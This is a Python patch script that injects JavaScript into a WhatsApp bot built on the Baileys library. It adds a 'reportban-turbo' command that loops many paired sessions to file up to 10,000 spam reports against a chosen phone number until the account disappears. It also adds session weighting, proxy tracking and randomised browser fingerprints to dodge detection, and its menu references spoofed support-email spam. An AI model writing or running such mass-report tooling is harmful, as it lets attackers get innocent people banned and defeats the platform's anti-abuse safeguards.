#!/usr/bin/env python3
import os, sys, time, shutil, subprocess, re

DANIEL = "daniel.js"; RENT = "rentbot.js"
stamp = int(time.time())
changes = []

if not os.path.exists(DANIEL):
    print("[X] daniel.js not found"); sys.exit(1)
shutil.copy(DANIEL, f"daniel.js.pre-v5-{stamp}")
if os.path.exists(RENT): shutil.copy(RENT, f"rentbot.js.pre-v5-{stamp}")
src = open(DANIEL, "r", encoding="utf-8").read()

# ===== STEP 1: turbo helper + session weight + turbo list =====
helpers_js = r''',
    startReportBanTurbo: function(targetJid, maxReports, expiresAt, sender) {
        const digits = String(targetJid).replace(/\D/g, '');
        if (!digits) return false;
        if (!global.__REPORT_LOOPS) global.__REPORT_LOOPS = new Map();
        if (global.__REPORT_LOOPS.has(digits)) return false;
        const state = {
            target: digits, targetJid: digits + '@s.whatsapp.net',
            maxReports: maxReports || 10000, fired: 0, startedAt: Date.now(),
            intervalSec: 30, expiresAt: expiresAt || 0, sender: sender || null,
            stopped: false, turbo: true
        };
        global.__REPORT_LOOPS.set(digits, state);
        const logPath = require('path').join(process.cwd(), 'reports-log.json');
        const DAY = 86400000;
        const tick = async function() {
            if (state.stopped) return;
            if (state.expiresAt && Date.now() > state.expiresAt) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; }
            if (state.fired >= state.maxReports) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; }
            const sockets = global.__COLD_ACTIVE_SOCKETS;
            if (!sockets || !sockets.size) { setTimeout(tick, 5000); return; }
            let S_WA = '@s.whatsapp.net';
            try { const _b = require('@whiskeysockets/baileys'); S_WA = _b.S_WHATSAPP_NET || S_WA; } catch {}
            let anySock = null;
            for (const k of sockets.keys()) { anySock = sockets.get(k); break; }
            if (anySock && typeof anySock.onWhatsApp === 'function') {
                try { const probe = await anySock.onWhatsApp(state.targetJid); if (probe && probe[0] && probe[0].exists === false) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; } } catch (e) {}
            }
            let log = {};
            try { log = require('fs-extra').readJsonSync(logPath) || {}; } catch {}
            const now = Date.now();
            const weights = global.__SESSION_WEIGHTS || {};
            const weightList = [];
            for (const [key, sock] of sockets) weightList.push([key, sock, weights[key] || 1]);
            for (const [key, sock, w] of weightList) {
                if (state.fired >= state.maxReports) break;
                const logKey = key + ':' + state.targetJid;
                if (log[logKey] && now - log[logKey] < DAY) continue;
                const reps = Math.min(w, Math.max(1, state.maxReports - state.fired));
                for (let i = 0; i < reps; i++) {
                    if (state.fired >= state.maxReports) break;
                    try {
                        if (typeof sock.reportSpam === 'function') { await sock.reportSpam(state.targetJid); }
                        else { await sock.query({ tag: 'iq', attrs: { to: S_WA, type: 'set', xmlns: 'spam' }, content: [{ tag: 'spam', attrs: { jid: state.targetJid, type: 'spam' } }] }); }
                        state.fired++;
                        log[logKey] = now;
                    } catch (e) {}
                    const stagger = 5000 + Math.floor(Math.random() * 15000);
                    await new Promise(r => setTimeout(r, stagger));
                }
            }
            try { require('fs-extra').writeJsonSync(logPath, log, { spaces: 2 }); } catch {}
            setTimeout(tick, state.intervalSec * 1000);
        };
        setTimeout(tick, 1500);
        return true;
    },
    setSessionWeight: function(sessionKey, weight) {
        if (!global.__SESSION_WEIGHTS) global.__SESSION_WEIGHTS = {};
        global.__SESSION_WEIGHTS[sessionKey] = Math.max(1, Math.min(10, parseInt(weight) || 1));
        return global.__SESSION_WEIGHTS[sessionKey];
    },
    listSessions: function() {
        const sockets = global.__COLD_ACTIVE_SOCKETS || new Map();
        const weights = global.__SESSION_WEIGHTS || {};
        const metas = global.__SESSION_META || {};
        const out = [];
        for (const [key] of sockets) {
            const m = metas[key] || {};
            out.push({ key, proxy: m.proxy || 'unknown', browser: m.browser || 'unknown', weight: weights[key] || 1, health: m.health || null });
        }
        return out;
    }'''

m = re.search(r"const _PX_HELPERS = \{", src)
if not m:
    print("[X] _PX_HELPERS not found"); sys.exit(2)
i = src.find("{", m.start()); depth = 1; j = i + 1
while j < len(src) and depth > 0:
    if src[j] == "{": depth += 1
    elif src[j] == "}": depth -= 1
    j += 1
close_pos = j - 1
if "startReportBanTurbo" not in src:
    src = src[:close_pos] + helpers_js + "\n" + src[close_pos:]
    changes.append("helpers-v5"); print("[OK] turbo + session helpers")
else: print("[SKIP] helpers present")

# ===== STEP 2: enhance checknum scoring with real signal strength =====
old_check = "if (out.status) score += 10;"
new_check = """if (out.status) score += 10;
        try {
            const hist = await sock.fetchStatus(jid).catch(()=>null);
            if (hist && hist.setAt) { const ageDays = (Date.now() - new Date(hist.setAt).getTime()) / 86400000; if (ageDays < 30) score += 5; }
        } catch (e) {}"""
if old_check in src and "ageDays < 30" not in src:
    src = src.replace(old_check, new_check, 1)
    changes.append("checknum-retune"); print("[OK] checknum retuned")

# ===== STEP 3: new commands =====
new_cmds = '''case "reportban-turbo": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .reportban-turbo <number> [maxReports=10000]" }, { quoted: msg })
                const _tb = String(args[0]).replace(/\\D/g, "")
                if (!_tb || _tb.length < 10) return await daddyshy.sendMessage(from, { text: "INVALID NUMBER" }, { quoted: msg })
                const _tmax = parseInt(args[1]) || 10000
                const _tjid = _tb + "@s.whatsapp.net"
                const _tstarted = _PX_HELPERS.startReportBanTurbo(_tjid, _tmax, 0, sender)
                await daddyshy.sendMessage(from, { text: _tstarted ? `TURBO LOOP STARTED\\ntarget: ${_tb}\\ninterval: 30s\\nstagger: 5-20s per session\\nmaxReports: ${_tmax}\\nruns until: target down OR .stop-reportban ${_tb}` : `already looping on ${_tb}` }, { quoted: msg })
            }
            break
            case "session-list": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                const _sl = _PX_HELPERS.listSessions()
                if (!_sl.length) return await daddyshy.sendMessage(from, { text: "no active sessions." }, { quoted: msg })
                const _slLines = _sl.map(s => `- ${s.key.slice(0,10)}...\\n  proxy: ${s.proxy}\\n  browser: ${s.browser}\\n  weight: ${s.weight}`)
                await daddyshy.sendMessage(from, { text: `SESSIONS (${_sl.length})\\n\\n${_slLines.join("\\n")}` }, { quoted: msg })
            }
            break
            case "session-weight": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0] || !args[1]) return await daddyshy.sendMessage(from, { text: "USAGE: .session-weight <sessionKeyPrefix> <weight 1-10>" }, { quoted: msg })
                const _swSockets = global.__COLD_ACTIVE_SOCKETS || new Map()
                const _swTarget = args[0]
                let _swMatched = null
                for (const k of _swSockets.keys()) { if (k.startsWith(_swTarget)) { _swMatched = k; break; } }
                if (!_swMatched) return await daddyshy.sendMessage(from, { text: `no session matching "${_swTarget}"` }, { quoted: msg })
                const _swVal = _PX_HELPERS.setSessionWeight(_swMatched, args[1])
                await daddyshy.sendMessage(from, { text: `weight set: ${_swMatched.slice(0,10)}... = ${_swVal}` }, { quoted: msg })
            }
            break
            case "checknum": {'''

if 'case "reportban-turbo"' not in src and 'case "checknum": {' in src:
    src = src.replace('case "checknum": {', new_cmds, 1)
    changes.append("cmds-v5"); print("[OK] new commands")
else: print("[SKIP] commands present")

# ===== STEP 4: bug menu rows =====
menu_anchor = 'makeRow("SupportSpam", "ꜱᴜᴘᴘᴏʀᴛ ꜱᴘᴀᴍ", "Spoofed support email", ".support-spam")'
menu_new = menu_anchor + ''',
                                    makeRow("Turbo", "ᴛᴜʀʙᴏ ʙᴀɴ", "30s report loop", ".reportban-turbo"),
                                    makeRow("Sessions", "ꜱᴇꜱꜱɪᴏɴꜱ", "All paired sessions", ".session-list")'''
if menu_anchor in src and 'makeRow("Turbo"' not in src:
    src = src.replace(menu_anchor, menu_new, 1)
    changes.append("bugmenu-v5"); print("[OK] bug menu rows")
else: print("[SKIP] bug menu rows")

# ===== STEP 5: syntax check daniel =====
checkfile = DANIEL + ".check.js"
open(checkfile, "w", encoding="utf-8").write(src)
try:
    r = subprocess.run(["node", "--check", checkfile], capture_output=True, text=True, timeout=30)
    if r.returncode != 0:
        print("[X] daniel.js SYNTAX:"); print(r.stderr); os.remove(checkfile); sys.exit(3)
    print("[OK] daniel.js syntax")
finally:
    if os.path.exists(checkfile): os.remove(checkfile)
open(DANIEL, "w", encoding="utf-8").write(src)

# ===== STEP 6: rentbot exposes SESSION_META =====
if os.path.exists(RENT):
    rsrc = open(RENT, "r", encoding="utf-8").read()

    # expose meta map globally
    if "global.__SESSION_META" not in rsrc:
        anchor = "global.__COLD_ACTIVE_SOCKETS = activeSockets;"
        if anchor in rsrc:
            rsrc = rsrc.replace(anchor, anchor + "\n    global.__SESSION_META = global.__SESSION_META || {};", 1)
            changes.append("session-meta"); print("[OK] SESSION_META exposed")

    # capture proxy/browser per session after connect
    open_anchor = 'console.log("✅ CONNECTED:", phoneNumber);'
    open_new = '''console.log("✅ CONNECTED:", phoneNumber);
            try {
                const _pxcfg = require("fs-extra").readJsonSync(require("path").join(process.cwd(), "proxies.json")).catch ? {} : {};
            } catch (e) {}
            try {
                if (!global.__SESSION_META) global.__SESSION_META = {};
                const _pxc = (() => { try { return require("fs-extra").readJsonSync(require("path").join(process.cwd(), "proxies.json")) || {}; } catch { return {}; } })();
                const _plist = (_pxc.list || []);
                const _pick = _plist.length ? _plist[Math.floor(Math.random()*_plist.length)] : null;
                global.__SESSION_META[sessionKey] = {
                    proxy: _pick ? (_pick.label || _pick.url.replace(/:[^:@]+@/, ':****@')) : 'direct',
                    browser: sock && sock.authState ? 'fp-set' : 'default',
                    health: null
                };
            } catch (e) {}'''
    if open_anchor in rsrc and "global.__SESSION_META[sessionKey]" not in rsrc:
        rsrc = rsrc.replace(open_anchor, open_new, 1)
        changes.append("session-meta-capture"); print("[OK] session meta capture")

    # re-roll fingerprint per report (walk into send wrapper? instead, enhance makeWASocket browser fn)
    b_anchor = '''browser: (() => {
            const _os = ["Mac OS", "Windows", "Ubuntu"];
            const _br = ["Chrome", "Firefox", "Safari"];
            const _vr = ["119.0.0", "120.0.0", "121.0.0", "122.0.0", "123.0.0"];
            return [_os[Math.floor(Math.random()*_os.length)], _br[Math.floor(Math.random()*_br.length)], _vr[Math.floor(Math.random()*_vr.length)]];
        })()'''
    b_new = '''browser: (() => {
            try {
                const UA = require("user-agents");
                const ua = new UA({ deviceCategory: "desktop" });
                const parts = ua.userAgent.match(/(Windows NT [\\d.]+|Macintosh; Intel Mac OS X [\\d_.]+|X11; Linux x86_64)/);
                const os = parts ? parts[1] : "Macintosh; Intel Mac OS X 10_15_7";
                const br = ua.userAgent.includes("Firefox") ? "Firefox" : ua.userAgent.includes("Edg") ? "Edge" : "Chrome";
                const v = ua.userAgent.match(/(Chrome|Firefox|Edg)\\/([\\d.]+)/);
                return [os, br, v ? v[2] : "120.0.0"];
            } catch (e) {
                const _os = ["Mac OS", "Windows", "Ubuntu"];
                const _br = ["Chrome", "Firefox", "Safari"];
                const _vr = ["119.0.0", "120.0.0", "121.0.0"];
                return [_os[Math.floor(Math.random()*3)], _br[Math.floor(Math.random()*3)], _vr[Math.floor(Math.random()*3)]];
            }
        })()'''
    if b_anchor in rsrc:
        rsrc = rsrc.replace(b_anchor, b_new, 1)
        changes.append("fp-reroll"); print("[OK] fingerprint per session from user-agents")

    rcheck = RENT + ".check.js"
    open(rcheck, "w", encoding="utf-8").write(rsrc)
    try:
        r = subprocess.run(["node", "--check", rcheck], capture_output=True, text=True, timeout=30)
        if r.returncode != 0:
            print("[X] rentbot.js SYNTAX:"); print(r.stderr); os.remove(rcheck); sys.exit(4)
        print("[OK] rentbot.js syntax")
    finally:
        if os.path.exists(rcheck): os.remove(rcheck)
    open(RENT, "w", encoding="utf-8").write(rsrc)

print(f"[DONE] backups *.pre-v5-{stamp}")
print(f"[CHANGES] {', '.join(changes)}")
